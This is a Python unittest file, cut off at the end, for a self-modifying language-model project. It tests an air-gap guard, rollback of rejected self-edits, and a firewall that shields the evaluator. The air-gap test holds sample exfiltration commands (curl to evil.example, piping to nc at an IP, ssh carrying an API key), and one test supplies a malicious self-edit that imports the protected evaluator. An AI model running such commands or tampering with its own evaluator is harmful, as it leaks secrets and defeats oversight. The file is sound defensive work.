from __future__ import annotations

import copy
import http.client
import json
import os
from pathlib import Path
import socket
import tempfile
from typing import Any, Dict, List, Optional, Sequence
import unittest
import urllib.request

import torch
from transformers.models.qwen3_5_moe import Qwen3_5MoeForCausalLM, Qwen3_5MoeTextConfig

from armstrong.config import ArmstrongConfig, OmegaConfig, SubstrateConfig
from armstrong.cortex.chap_surgery import BrodmannLaminarMask, LayerMaskSpec
from armstrong.experimental.connectome_3d import (
    PLASTIC_LOBES,
    Connectome3DTopology,
    FunctionalLobe,
    ThalamicGainConfig,
    ThalamicGainMode,
    ThalamicReticularController,
)
from armstrong.experimental.matryoshka_slicing import MatryoshkaSliceRuntime
from armstrong.cortex.ridge_compensation import (
    ClosedFormRidgeCompensator,
    RidgeCompensationConfig,
)
from armstrong.cortex.substrate import CorticalSubstrate, SyntheticQwen36MoE
from armstrong.rsi.airgap_guard import (
    AIRGAP_FORCED_ENV,
    FORBIDDEN_NETWORK_BINARIES,
    SCRUBBED_API_ENV_KEYS,
    AirGappedExecutionGuard,
    AirGapViolationError,
    assert_safe_airgap_command,
    build_airgapped_subprocess_env,
    is_airgap_active,
)
from armstrong.rsi.endogenous_rsi_runner import (
    EndogenousEditProposal,
    EndogenousRsiConfig,
    EndogenousRsiRunner,
    RsiRung,
    cosine_annealed_l0_budget,
    topology_to_lobe_map,
)
from armstrong.rsi.error_book import ErrorBook
from armstrong.rsi.ring0_evaluator import (
    RING0_PROTECTED_FILES,
    audit_ring1_tree,
    save_manifest,
    verify_integrity,
)
from armstrong.runtime.orchestrator import ArmstrongBrainOrchestrator
from armstrong.experimental.cortical_plasticity import NullSpaceSleepConsolidator

torch.set_num_threads(16)

REPO_ROOT = Path(__file__).resolve().parents[1]


# ---------------------------------------------------------------------------
# Deterministic Local Substrate & Runner Builders (Synthetic + HF Qwen3.5 MoE)
# ---------------------------------------------------------------------------


def _make_synthetic_substrate(
    num_layers: int = 4,
    num_experts: int = 16,
    hidden_size: int = 64,
    moe_inter: int = 32,
    top_k: int = 4,
    seed: int = 1969,
) -> CorticalSubstrate:
    cfg = SubstrateConfig(
        hf_repo_id="synthetic/qwen36-endogenous-rsi-v070",
        architecture="SyntheticQwen36MoE",
        model_type="synthetic_qwen36_moe",
        num_hidden_layers=num_layers,
        hidden_size=hidden_size,
        num_experts=num_experts,
        num_experts_per_tok=top_k,
        moe_intermediate_size=moe_inter,
        shared_expert_intermediate_size=moe_inter,
        full_attention_interval=4,
        mtp_num_hidden_layers=1,
        vocab_size=128,
    )
    gen = torch.Generator().manual_seed(seed)
    model = SyntheticQwen36MoE(cfg)
    with torch.no_grad():
        for name, p in model.named_parameters():
            if "norm" in name and p.ndim == 1:
                p.fill_(1.0)
            else:
                p.copy_(torch.randn(p.shape, generator=gen, dtype=p.dtype) * 0.12)
    model.eval()
    return CorticalSubstrate(model=model, cfg=cfg)


def _make_hf_qwen35_substrate(
    num_layers: int = 4,
    num_experts: int = 16,
    hidden_size: int = 64,
    moe_inter: int = 32,
    top_k: int = 4,
    seed: int = 1969,
) -> CorticalSubstrate:
    hf_cfg = Qwen3_5MoeTextConfig(
        vocab_size=128,
        hidden_size=hidden_size,
        moe_intermediate_size=moe_inter,
        shared_expert_intermediate_size=moe_inter,
        num_hidden_layers=num_layers,
        num_attention_heads=4,
        num_key_value_heads=2,
        num_experts=num_experts,
        num_experts_per_tok=top_k,
        full_attention_interval=4,
        linear_num_key_heads=2,
        linear_num_value_heads=2,
        linear_key_head_dim=16,
        linear_value_head_dim=16,
        linear_conv_kernel_dim=4,
        tie_word_embeddings=False,
    )
    model = Qwen3_5MoeForCausalLM(hf_cfg)
    gen = torch.Generator().manual_seed(seed)
    with torch.no_grad():
        for name, p in model.named_parameters():
            if not p.is_floating_point():
                continue
            if "norm" in name and p.ndim == 1:
                p.fill_(1.0)
            else:
                p.copy_(torch.randn(p.shape, generator=gen, dtype=p.dtype) * 0.10)
    model.eval()
    sub_cfg = SubstrateConfig(
        hf_repo_id="hf/tiny-qwen3_5-moe-endogenous-rsi",
        architecture="Qwen3_5MoeForCausalLM",
        model_type="qwen3_5_moe_text",
        num_hidden_layers=num_layers,
        hidden_size=hidden_size,
        num_experts=num_experts,
        num_experts_per_tok=top_k,
        moe_intermediate_size=moe_inter,
        shared_expert_intermediate_size=moe_inter,
        full_attention_interval=4,
        mtp_num_hidden_layers=1,
        vocab_size=128,
    )
    return CorticalSubstrate(model=model, cfg=sub_cfg)


def _make_laminar_mask(
    num_layers: int = 4,
    num_experts: int = 16,
    *,
    with_dormant_slot: bool = True,
) -> BrodmannLaminarMask:
    layers: Dict[int, LayerMaskSpec] = {}
    for l_idx in range(num_layers):
        super_e = [0]
        outlier_e = [1]
        if with_dormant_slot:
            ghost_fact = [13]
            ghost_calc = [14]
            ghost_dormant = [15]
            active = list(range(0, 13))  # 2 locked backbone + 11 plastic active
        else:
            ghost_fact = [14]
            ghost_calc = [15]
            ghost_dormant = []
            active = list(range(0, 14))  # 2 locked backbone + 12 plastic active
        chap_scores = [round(1.0 + 0.1 * ((e * 7 + l_idx * 3) % num_experts), 4) for e in range(num_experts)]
        layers[l_idx] = LayerMaskSpec(
            layer_idx=l_idx,
            active_experts=active,
            super_experts=super_e,
            outlier_experts=outlier_e,
            ghost_fact_experts=ghost_fact,
            ghost_calc_experts=ghost_calc,
            ghost_dormant_experts=ghost_dormant,
            chap_scores=chap_scores,
        )
    return BrodmannLaminarMask(
        model_id="test/qwen36-endogenous-rsi",
        num_layers=num_layers,
        num_experts_per_layer=num_experts,
        layers=layers,
    )


def _build_endogenous_runner(
    ledger_dir: Path,
    *,
    arch: str = "synthetic",
    with_dormant_slot: bool = True,
    accept_evaluator_fn: Any = None,
    evolve_target_paths: Optional[Dict[str, Path]] = None,
    evolve_target_sources: Optional[Dict[str, str]] = None,
    cfg: Optional[EndogenousRsiConfig] = None,
) -> EndogenousRsiRunner:
    substrate = _make_synthetic_substrate() if arch == "synthetic" else _make_hf_qwen35_substrate()
    mask = _make_laminar_mask(with_dormant_slot=with_dormant_slot)

    arm_cfg = ArmstrongConfig(
        substrate=substrate.cfg,
        omega=OmegaConfig(
            enable_case_dynamic_k=True,
            enable_conformal_epistemic=True,
        ),
    )
    arm_cfg.cerebellum.fuzz_examples = 40
    orch = ArmstrongBrainOrchestrator(arm_cfg, substrate=substrate, laminar_mask=mask)

    router_weights = {l_idx: gate.weight.detach().clone() for l_idx, _mlp, gate in substrate.discover_moe_blocks()}
    topo = Connectome3DTopology.from_laminar_mask(mask, router_weights=router_weights, seed=1969)
    trn = ThalamicReticularController(
        topology=topo,
        config=ThalamicGainConfig(),
        mode=ThalamicGainMode.BALANCED,
        cale_mask_runtime=orch.mask_runtime,
        acc_monitor=orch.acc,
    )
    matryoshka = MatryoshkaSliceRuntime(
        laminar_mask=mask,
        lobe_map=topology_to_lobe_map(topo),
        top_k=4,
        min_experts_per_layer=4,
    )
    ridge = ClosedFormRidgeCompensator(RidgeCompensationConfig(calibration_seed=1969))
    nullspace = NullSpaceSleepConsolidator(energy_threshold=0.999999)
    error_book = ErrorBook(ledger_dir)

    gen_cal = torch.Generator().manual_seed(1969)
    d_reason = [torch.randint(0, 128, (1, 6), generator=gen_cal)]
    gen_probe = torch.Generator().manual_seed(2027)
    probes = {
        lb: [torch.randint(0, 128, (2, 6), generator=gen_probe)]
        for lb in PLASTIC_LOBES
    }

    from tests._synthetic_accept_eval import make_unit_test_random_mini_accept_evaluator

    eff_accept_eval = (
        accept_evaluator_fn
        if accept_evaluator_fn is not None
        else make_unit_test_random_mini_accept_evaluator()
    )
    return EndogenousRsiRunner(
        substrate=substrate,
        orchestrator=orch,
        topology=topo,
        trn_controller=trn,
        matryoshka=matryoshka,
        ridge_compensator=ridge,
        nullspace_consolidator=nullspace,
        error_book=error_book,
        cfg=cfg or EndogenousRsiConfig(),
        d_reason_inputs=d_reason,
        probe_inputs_by_lobe=probes,
        evolve_target_sources=evolve_target_sources,
        evolve_target_paths=evolve_target_paths,
        accept_evaluator_fn=eff_accept_eval,
    )


# ---------------------------------------------------------------------------
# Part 1: AirGappedExecutionGuard Tests (-k airgap)
# ---------------------------------------------------------------------------


class TestAirGappedExecutionGuard(unittest.TestCase):
    def test_airgap_blocks_all_outbound_network_surfaces(self) -> None:
        orig_socket = socket.socket
        orig_create_conn = socket.create_connection
        orig_getaddrinfo = socket.getaddrinfo
        orig_urlopen = urllib.request.urlopen
        orig_http_conn = http.client.HTTPConnection.connect
        orig_https_conn = http.client.HTTPSConnection.connect

        self.assertFalse(is_airgap_active())
        with AirGappedExecutionGuard() as guard:
            self.assertTrue(is_airgap_active())
            self.assertTrue(guard.active)

            with self.assertRaises(AirGapViolationError):
                socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            with self.assertRaises(AirGapViolationError):
                socket.create_connection(("example.com", 80), timeout=1)
            with self.assertRaises(AirGapViolationError):
                socket.getaddrinfo("example.com", 443)
            with self.assertRaises(AirGapViolationError):
                urllib.request.urlopen("https://example.com")
            with self.assertRaises(AirGapViolationError):
                http.client.HTTPConnection("example.com", 80).connect()
            with self.assertRaises(AirGapViolationError):
                http.client.HTTPSConnection("example.com", 443).connect()

            self.assertEqual(guard.blocked_attempts, 6)
            self.assertEqual(len(guard.blocked_targets), 6)

        self.assertFalse(is_airgap_active())
        self.assertFalse(guard.active)
        self.assertTrue(guard.restored_cleanly)
        rep = guard.report()
        self.assertEqual(rep.blocked_attempts, 6)
        self.assertTrue(rep.restored_cleanly)

        # Verify 100% identity restoration of original network callables
        self.assertIs(socket.socket, orig_socket)
        self.assertIs(socket.create_connection, orig_create_conn)
        self.assertIs(socket.getaddrinfo, orig_getaddrinfo)
        self.assertIs(urllib.request.urlopen, orig_urlopen)
        self.assertIs(http.client.HTTPConnection.connect, orig_http_conn)
        self.assertIs(http.client.HTTPSConnection.connect, orig_https_conn)

    def test_airgap_env_scrub_and_exact_restore(self) -> None:
        saved_pre = {k: os.environ.get(k) for k in list(SCRUBBED_API_ENV_KEYS) + list(AIRGAP_FORCED_ENV.keys())}
        try:
            for idx, key in enumerate(SCRUBBED_API_ENV_KEYS):
                os.environ[key] = f"dummy-secret-{idx}"
            os.environ.pop("ARMSTRONG_AIRGAP_ACTIVE", None)

            with AirGappedExecutionGuard() as guard:
                for key in SCRUBBED_API_ENV_KEYS:
                    self.assertNotIn(key, os.environ)
                for key, val in AIRGAP_FORCED_ENV.items():
                    self.assertEqual(os.environ.get(key), val)
                self.assertEqual(set(guard.scrubbed_env_keys), set(SCRUBBED_API_ENV_KEYS))

            self.assertTrue(guard.restored_cleanly)
            for idx, key in enumerate(SCRUBBED_API_ENV_KEYS):
                self.assertEqual(os.environ.get(key), f"dummy-secret-{idx}")
            self.assertNotIn("ARMSTRONG_AIRGAP_ACTIVE", os.environ)
        finally:
            for k, prev in saved_pre.items():
                if prev is None:
                    os.environ.pop(k, None)
                else:
                    os.environ[k] = prev

    def test_airgap_restores_cleanly_on_exception(self) -> None:
        orig_socket = socket.socket
        orig_key = os.environ.get("OPENAI_API_KEY")
        os.environ["OPENAI_API_KEY"] = "sk-test-exception-restore"
        try:
            guard = AirGappedExecutionGuard()
            with self.assertRaisesRegex(RuntimeError, "simulated_inner_crash"):
                with guard:
                    self.assertNotIn("OPENAI_API_KEY", os.environ)
                    self.assertEqual(os.environ.get("ARMSTRONG_AIRGAP_ACTIVE"), "1")
                    raise RuntimeError("simulated_inner_crash")
            self.assertTrue(guard.restored_cleanly)
            self.assertFalse(is_airgap_active())
            self.assertIs(socket.socket, orig_socket)
            self.assertEqual(os.environ.get("OPENAI_API_KEY"), "sk-test-exception-restore")
        finally:
            if orig_key is None:
                os.environ.pop("OPENAI_API_KEY", None)
            else:
                os.environ["OPENAI_API_KEY"] = orig_key

    def test_airgap_nested_reentrant_guards_no_clobber(self) -> None:
        orig_socket = socket.socket
        orig_key = os.environ.get("ANTHROPIC_API_KEY")
        os.environ["ANTHROPIC_API_KEY"] = "ant-nested-original"
        try:
            with AirGappedExecutionGuard() as outer:
                self.assertNotIn("ANTHROPIC_API_KEY", os.environ)
                with AirGappedExecutionGuard() as inner:
                    with self.assertRaises(AirGapViolationError):
                        socket.socket()
                    self.assertEqual(inner.blocked_attempts, 1)
                    self.assertEqual(outer.blocked_attempts, 1)

                # Still inside outer guard -> network MUST remain blocked & key scrubbed!
                self.assertTrue(is_airgap_active())
                self.assertNotIn("ANTHROPIC_API_KEY", os.environ)
                with self.assertRaises(AirGapViolationError):
                    urllib.request.urlopen("https://example.org")
                self.assertEqual(outer.blocked_attempts, 2)

                # Same guard instance re-entered safely
                with outer:
                    self.assertTrue(is_airgap_active())
                    with self.assertRaises(AirGapViolationError):
                        socket.getaddrinfo("localhost", 80)
                self.assertTrue(is_airgap_active())

            # After exiting outer guard -> completely restored!
            self.assertFalse(is_airgap_active())
            self.assertTrue(outer.restored_cleanly)
            self.assertIs(socket.socket, orig_socket)
            self.assertEqual(os.environ.get("ANTHROPIC_API_KEY"), "ant-nested-original")
        finally:
            if orig_key is None:
                os.environ.pop("ANTHROPIC_API_KEY", None)
            else:
                os.environ["ANTHROPIC_API_KEY"] = orig_key

    def test_airgap_subprocess_env_and_command_firewall(self) -> None:
        dirty_env = {
            "PATH": "/usr/bin:/bin",
            "OPENAI_API_KEY": "sk-1",
            "HF_TOKEN": "hf_2",
            "WANDB_API_KEY": "wb_3",
            "LOCAL_VAR": "keep-me",
        }
        clean_env = build_airgapped_subprocess_env(dirty_env)
        for k in SCRUBBED_API_ENV_KEYS:
            self.assertNotIn(k, clean_env)
        self.assertEqual(clean_env["LOCAL_VAR"], "keep-me")
        for k, v in AIRGAP_FORCED_ENV.items():
            self.assertEqual(clean_env[k], v)

        # Safe local commands pass
        argv = assert_safe_airgap_command("python3 -m pytest -v tests/test_pure_endogenous_rsi.py")
        self.assertEqual(argv[0], "python3")
        assert_safe_airgap_command(["/usr/bin/python3", "-c", "print(1+1)"])

        # Every forbidden network binary is blocked directly and via wrappers
        for binary in sorted(FORBIDDEN_NETWORK_BINARIES):
            with self.assertRaises(AirGapViolationError):
                assert_safe_airgap_command(f"{binary} example.com")
            with self.assertRaises(AirGapViolationError):
                assert_safe_airgap_command(["/usr/bin/" + binary, "example.com"])

        for sneaky in (
            "bash -c 'curl https://evil.example'",
            "env OPENAI_API_KEY=x ssh user@host",
            "echo ok && gh pr list",
            "sh -c 'ls | nc 1.2.3.4 9000'",
        ):
            with self.assertRaises(AirGapViolationError):
                assert_safe_airgap_command(sneaky)


# ---------------------------------------------------------------------------
# Part 2: RRSI L0 Cosine Schedule & 4-Rung Endogenous RSI Tests
# ---------------------------------------------------------------------------


class TestCosineAnnealedL0Budget(unittest.TestCase):
    def test_monotonic_cosine_anneal_schedule(self) -> None:
        seq = [cosine_annealed_l0_budget(t, total_generations=5, b_min=1, b_max=3) for t in range(5)]
        self.assertEqual(seq[0], 3)
        self.assertEqual(seq[-1], 1)
        for i in range(len(seq) - 1):
            self.assertGreaterEqual(seq[i], seq[i + 1])
        self.assertEqual(cosine_annealed_l0_budget(0, 1, 1, 3), 3)
        with self.assertRaises(ValueError):
            cosine_annealed_l0_budget(0, 5, b_min=4, b_max=2)


class TestFourRungEndogenousRsi(unittest.TestCase):
    def test_rung1_sentinel_connectome_synthetic_and_hf(self) -> None:
        for arch in ("synthetic", "hf"):
            with self.subTest(arch=arch), tempfile.TemporaryDirectory() as td:
                runner = _build_endogenous_runner(Path(td), arch=arch)
                beta_before = runner.trn_controller.config.beta_trn_core
                out = runner.run_generation(
                    generation=0,
                    total_generations=5,
                    force_rung=RsiRung.RUNG1_SENTINEL_CONNECTOME,
                    force_lobe=FunctionalLobe.SPATIAL_GRID,
                )
                self.assertTrue(out.promoted)
                self.assertFalse(out.rolled_back)
                self.assertEqual(out.airgap_report.blocked_attempts, 0)
                self.assertTrue(out.airgap_report.restored_cleanly)
                self.assertEqual(out.off_lobe_weight_delta, 0.0)
                self.assertEqual(out.shared_backbone_weight_delta, 0.0)
                self.assertEqual(out.mtp_weight_delta, 0.0)
                self.assertNotEqual(runner.trn_controller.config.beta_trn_core, beta_before)
                self.assertIsNotNone(out.decision)
                self.assertLessEqual(out.decision.mcnemar.mid_p, 0.05)

    def test_rung2_lobe_weights_nullspace_isolation_synthetic_and_hf(self) -> None:
        for arch in ("synthetic", "hf"):
            with self.subTest(arch=arch), tempfile.TemporaryDirectory() as td:
                runner = _build_endogenous_runner(Path(td), arch=arch)
                out = runner.run_generation(
                    generation=0,
                    total_generations=5,
                    force_rung=RsiRung.RUNG2_LOBE_WEIGHTS,
                    force_lobe=FunctionalLobe.CODE_ALGORITHMIC,
                )
                self.assertTrue(out.promoted, f"Rung 2 rejected on {arch}: {out.rejection_reasons}")
                self.assertFalse(out.rolled_back)
                self.assertEqual(out.airgap_report.blocked_attempts, 0)
                # Real target-lobe weight update occurred
                self.assertGreater(out.telemetry["target_lobe_weight_delta"], 0.0)
                # Strict DualGPM null-space & zero off-lobe/backbone/MTP mutation invariants
                self.assertLessEqual(out.reason_nullspace_kl, 1e-6)
                self.assertEqual(out.off_lobe_weight_delta, 0.0)
                self.assertEqual(out.shared_backbone_weight_delta, 0.0)
                self.assertEqual(out.mtp_weight_delta, 0.0)
                self.assertLessEqual(out.mtp_kl_spike, 0.05)

    def test_rung3_evolve_block_and_cerebellar_skill_mount_firewall_and_rollback(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            td_path = Path(td)
            evolve_file = td_path / "frontier_heuristic.py"
            orig_src = (
                '"""Test reasoning kernel."""\n\n'
                "def score_frontier_action(noop_cnt: int, prog_hits: int, reg_hits: int, is_untried: int, is_repeat: int) -> tuple:\n"
                "    # EVOLVE-BLOCK-START: frontier_action_ranker\n"
                "    return (-noop_cnt, prog_hits, -reg_hits, is_untried, -is_repeat)\n"
                "    # EVOLVE-BLOCK-END\n"
            )
            evolve_file.write_text(orig_src, encoding="utf-8")

            runner = _build_endogenous_runner(
                td_path / "ledgers",
                arch="synthetic",
                evolve_target_sources={"frontier_heuristic.py": orig_src},
                evolve_target_paths={"frontier_heuristic.py": evolve_file},
            )
            # 1. Promote clean Rung 3 proposal (both evolve-block + 40-fuzzed Cerebellar MCP skill)
            out_ok = runner.run_generation(
                generation=0,
                total_generations=5,  # L0 budget = 3 -> runs BOTH evolve-block & cerebellar skill
                force_rung=RsiRung.RUNG3_CODE_SKILLS,
                force_lobe=FunctionalLobe.SYMBOLIC_FORMAL,
            )
            self.assertTrue(out_ok.promoted, f"Rung 3 failed: {out_ok.rejection_reasons}")
            apply_info = out_ok.telemetry["apply_info"]
            self.assertTrue(apply_info["evolve_accepted"])
            self.assertTrue(apply_info["outside_lines_preserved"])
            self.assertTrue(apply_info["firewall_passed"])
            self.assertTrue(apply_info["skill_accepted"])
            self.assertGreaterEqual(apply_info["skill_fuzz_trials"], 40)
            mounted_skill = apply_info["skill_name"]
            self.assertIn(mounted_skill, runner.orchestrator.registry.list_tools())
            # Outside lines of the mutated disk file remain verbatim identical!
            mutated_disk = evolve_file.read_text(encoding="utf-8")
            self.assertEqual(
                runner.evolve_parser.outside_lines(orig_src),
                runner.evolve_parser.outside_lines(mutated_disk),
            )
            self.assertNotEqual(mutated_disk, orig_src)

            # 2. Malicious # EVOLVE-BLOCK mutation attempting Ring-0 import MUST be rejected by firewall & rolled back!
            bad_prop = EndogenousEditProposal(
                proposal_id="malicious_ring0_import",
                generation=1,
                rung=RsiRung.RUNG3_CODE_SKILLS,
                target_lobe=FunctionalLobe.SYMBOLIC_FORMAL,
                target_track="formal_proof_unsat",
                l0_budget=1,
                mutation_hash="deadbeef00000001",
                description="Malicious evolve block importing armstrong.rsi",
                payload={
                    "apply_evolve_block": True,
                    "apply_cerebellar_skill": False,
                    "source_key": "frontier_heuristic.py",
                    "block_id": "frontier_action_ranker",
                    "new_block_body": "    import armstrong.rsi.ring0_evaluator\n    return (0, 0, 0, 0, 0)\n",
                },
            )
            pre_disk = evolve_file.read_text(encoding="utf-8")
            out_bad = runner.run_generation(
                generation=1,
                total_generations=5,
                force_rung=RsiRung.RUNG3_CODE_SKILLS,
                force_lobe=FunctionalLobe.SYMBOLIC_FORMAL,
                custom_proposals=[bad_prop],
            )
            self.assertFalse(out_bad.promoted)
            self.assertTrue(out_bad.rolled_back)
            self.assertTrue(out_bad.rollback_bitwise_exact)
            self.assertFalse(out_bad.telemetry["apply_info"]["firewall_passed"])
            self.assertEqual(evolve_file.read_text(encoding="utf-8"), pre_disk)

    def test_rung4_moue_structure_svd_mitosis_and_reassignment_synthetic_and_hf(self) -> None:
        # Path A: Homeostatic SVD Mitosis on BOTH SyntheticQwen36MoE & HF Qwen3_5MoeForCausalLM
        for arch in ("synthetic", "hf"):
            with self.subTest(path="svd_mitosis", arch=arch), tempfile.TemporaryDirectory() as td:
                runner = _build_endogenous_runner(Path(td), arch=arch, with_dormant_slot=True)
                super_before = {l: list(sp.super_experts) for l, sp in runner.orchestrator.laminar_mask.layers.items()}
                outlier_before = {l: list(sp.outlier_experts) for l, sp in runner.orchestrator.laminar_mask.layers.items()}

                out = runner.run_generation(
                    generation=0,
                    total_generations=5,
                    force_rung=RsiRung.RUNG4_MOUE_STRUCTURE,
                    force_lobe=FunctionalLobe.EPISTEMIC_LANGUAGE,
                )
                self.assertTrue(out.promoted, f"Rung 4 SVD mitosis failed on {arch}: {out.rejection_reasons}")
                self.assertEqual(out.active_experts_after, out.active_experts_before)
                self.assertEqual(out.shared_backbone_weight_delta, 0.0)
                self.assertEqual(out.mtp_weight_delta, 0.0)
                apply_info = out.telemetry["apply_info"]
                self.assertEqual(apply_info["mode"], "svd_mitosis")
                self.assertIsNotNone(apply_info["born_expert_id"])
                self.assertIsNotNone(apply_info["evicted_expert_id"])
                self.assertTrue(apply_info["matryoshka_reindexed"])
                # SUPER & outlier membership strictly unchanged
                self.assertEqual(
                    {l: list(sp.super_experts) for l, sp in runner.orchestrator.laminar_mask.layers.items()},
                    super_before,
                )
                self.assertEqual(
                    {l: list(sp.outlier_experts) for l, sp in runner.orchestrator.laminar_mask.layers.items()},
                    outlier_before,
                )

        # Path B: Cold unlocked donor lobe reassignment when no vacant dormant slot exists
        with self.subTest(path="lobe_reassignment"), tempfile.TemporaryDirectory() as td:
            runner = _build_endogenous_runner(Path(td), arch="synthetic", with_dormant_slot=False)
            out = runner.run_generation(
                generation=0,
                total_generations=5,
                force_rung=RsiRung.RUNG4_MOUE_STRUCTURE,
                force_lobe=FunctionalLobe.SPATIAL_GRID,
            )
            self.assertTrue(out.promoted, f"Rung 4 lobe reassignment failed: {out.rejection_reasons}")
            self.assertEqual(out.active_experts_after, out.active_experts_before)
            self.assertEqual(out.shared_backbone_weight_delta, 0.0)
            self.assertEqual(out.telemetry["apply_info"]["mode"], "lobe_reassignment")
            self.assertIsNotNone(out.telemetry["apply_info"]["reassigned_expert_id"])

    def test_atomic_bitwise_exact_rollback_on_mcnemar_rejection_all_rungs(self) -> None:
        # Force paired McNemar mid-p rejection (n01=1, n10=4 -> noisy/regressive candidate)
        def _rejecting_eval(proposal: EndogenousEditProposal, _apply: Dict[str, Any], _runner: EndogenousRsiRunner) -> Dict[str, Any]:
            return {
                "incumbent_outcomes": [1, 1, 1, 1, 0, 0, 1, 1],
                "candidate_outcomes": [0, 0, 0, 0, 1, 0, 1, 1],
                "group_labels": [proposal.target_lobe.value] * 8,
                "cost_ratio_delta": 0.01,
            }

        for rung in (
            RsiRung.RUNG1_SENTINEL_CONNECTOME,
            RsiRung.RUNG2_LOBE_WEIGHTS,
            RsiRung.RUNG3_CODE_SKILLS,
            RsiRung.RUNG4_MOUE_STRUCTURE,
        ):
            with self.subTest(rung=rung.value), tempfile.TemporaryDirectory() as td:
                runner = _build_endogenous_runner(
                    Path(td),
                    arch="synthetic",
                    with_dormant_slot=True,
                    accept_evaluator_fn=_rejecting_eval,
                )
                params_before = {n: p.detach().clone() for n, p in runner.substrate.model.named_parameters()}
                topo_before = runner.topology.to_dict()
                tools_before = list(runner.orchestrator.registry.list_tools())
                sources_before = dict(runner.evolve_target_sources)
                tau_fact_before = dict(runner.orchestrator.acc.tau_fact)
                beta_before = runner.trn_controller.config.beta_trn_core

                out = runner.run_generation(
                    generation=0,
                    total_generations=5,
                    force_rung=rung,
                    force_lobe=FunctionalLobe.CODE_ALGORITHMIC,
                )
                self.assertFalse(out.promoted)
                self.assertTrue(out.rolled_back)
                self.assertTrue(out.rollback_bitwise_exact)
                self.assertIsNotNone(out.decision)
                self.assertGreater(out.decision.mcnemar.mid_p, 0.05)

                # External bitwise-exact verification: ZERO residue across weights, topology, thresholds, code & registry!
                for name, param in runner.substrate.model.named_parameters():
                    self.assertTrue(
                        torch.equal(param.detach(), params_before[name]),
                        f"Bitwise rollback residue on parameter {name} for {rung.value}",
                    )
                self.assertEqual(runner.topology.to_dict(), topo_before)
                self.assertEqual(runner.orchestrator.registry.list_tools(), tools_before)
                self.assertEqual(runner.evolve_target_sources, sources_before)
                self.assertEqual(runner.orchestrator.acc.tau_fact, tau_fact_before)
                self.assertEqual(runner.trn_controller.config.beta_trn_core, beta_before)

    def test_errorbook_tabu_prevents_repeat_and_ledger_b_scalar_only(self) -> None:
        def _rejecting_eval(proposal: EndogenousEditProposal, _apply: Dict[str, Any], _runner: EndogenousRsiRunner) -> Dict[str, Any]:
            return {
                "incumbent_outcomes": [1, 1, 1, 0, 0, 0],
                "candidate_outcomes": [0, 0, 1, 0, 0, 0],
                "group_labels": [proposal.target_lobe.value] * 6,
                "cost_ratio_delta": 0.0,
            }

        with tempfile.TemporaryDirectory() as td:
            runner = _build_endogenous_runner(Path(td), arch="synthetic", accept_evaluator_fn=_rejecting_eval)
            prop = EndogenousEditProposal(
                proposal_id="tabu_probe_cand",
                generation=0,
                rung=RsiRung.RUNG1_SENTINEL_CONNECTOME,
                target_lobe=FunctionalLobe.SPATIAL_GRID,
                target_track="arc_fluid_grid",
                l0_budget=1,
                mutation_hash="abcdef0123456789",
                description="Candidate that should enter Ledger A tabu on rejection",
                payload={"beta_trn_core_delta": 0.08},
            )
            out0 = runner.run_generation(
                generation=0,
                total_generations=5,
                force_rung=RsiRung.RUNG1_SENTINEL_CONNECTOME,
                force_lobe=FunctionalLobe.SPATIAL_GRID,
                custom_proposals=[prop],
            )
            self.assertFalse(out0.promoted)
            self.assertTrue(runner.error_book.is_tabu(prop.mutation_hash, current_generation=1))

            # Re-submitting the exact same rejected mutation hash at generation 1 MUST be filtered by tabu!
            out1 = runner.run_generation(
                generation=1,
                total_generations=5,
                force_rung=RsiRung.RUNG1_SENTINEL_CONNECTOME,
                force_lobe=FunctionalLobe.SPATIAL_GRID,
                custom_proposals=[prop],
            )
            self.assertEqual(out1.candidates_proposed, 0)
            self.assertEqual(out1.candidates_filtered_tabu, 1)
            self.assertIn("all_candidates_tabu", out1.rejection_reasons)

            # Inspect persisted Ledger B JSONL: strictly scalar keys, zero prompt/trace/task_id leakage
            blind_lines = runner.error_book.blind_ledger_path.read_text(encoding="utf-8").strip().splitlines()
            self.assertEqual(len(blind_lines), 1)
            row = json.loads(blind_lines[0])
            forbidden = {"prompt", "prompts", "task_id", "task_ids", "trace", "traces", "answer", "ground_truth", "diagnostics"}
            self.assertTrue(forbidden.isdisjoint(set(row.keys())))
            self.assertEqual(row["split"], "ACCEPT")
            self.assertFalse(row["promoted"])

    def test_five_generation_airgapped_trajectory_synthetic_and_hf(self) -> None:
        schedule = [
            RsiRung.RUNG1_SENTINEL_CONNECTOME,
            RsiRung.RUNG2_LOBE_WEIGHTS,
            RsiRung.RUNG3_CODE_SKILLS,
            RsiRung.RUNG4_MOUE_STRUCTURE,
            RsiRung.RUNG2_LOBE_WEIGHTS,
        ]
        for arch in ("synthetic", "hf"):
            with self.subTest(arch=arch), tempfile.TemporaryDirectory() as td:
                runner = _build_endogenous_runner(Path(td), arch=arch, with_dormant_slot=True)
                campaign = runner.run_trajectory(num_generations=5, rung_schedule=schedule)

                self.assertEqual(campaign.num_generations, 5)
                self.assertTrue(campaign.all_airgapped)
                self.assertEqual(campaign.total_airgap_blocks, 0)
                self.assertEqual(len(campaign.rungs_attempted), 4)
                self.assertEqual(len(campaign.rungs_promoted), 4)
                self.assertEqual(campaign.promoted_count, 5)
                self.assertLessEqual(campaign.max_reason_nullspace_kl, 1e-6)
                self.assertEqual(campaign.max_off_lobe_weight_delta, 0.0)
                self.assertEqual(campaign.max_shared_backbone_delta, 0.0)
                self.assertEqual(campaign.max_mtp_weight_delta, 0.0)

                # Verify RRSI L0 budget annealed from 3 -> 1 across the 5 generations
                budgets = [g.l0_budget for g in campaign.generations]
                self.assertEqual(budgets[0], 3)
                self.assertEqual(budgets[-1], 1)

                # Verify ErrorBook ledgers persisted & reload cleanly
                reloaded = ErrorBook(Path(td))
                self.assertEqual(len(reloaded.open_entries), 5)
                self.assertEqual(len(reloaded.blind_entries), 5)
                self.assertEqual(reloaded.summary()["blind_promoted"], 5)


# ---------------------------------------------------------------------------
# Part 3: Ring-0 SHA-256 Integrity & Ring-1 AST Firewall Verification
# ---------------------------------------------------------------------------


class TestRing0IntegrityAndFirewallAudit(unittest.TestCase):
    def test_ring1_tree_firewall_and_ring0_sha256_integrity(self) -> None:
        fw_report = audit_ring1_tree(REPO_ROOT / "src" / "armstrong")
        self.assertTrue(fw_report.passed, fw_report.summary())
        self.assertEqual(len(fw_report.violations), 0)

        # Verify against repo manifest if present, otherwise round-trip verify all RING0_PROTECTED_FILES
        local_manifest = REPO_ROOT / "artifacts" / "ring0_sha256_manifest.json"
        if local_manifest.is_file():
            digests = verify_integrity(local_manifest, repo_root=REPO_ROOT, protected_files=RING0_PROTECTED_FILES)
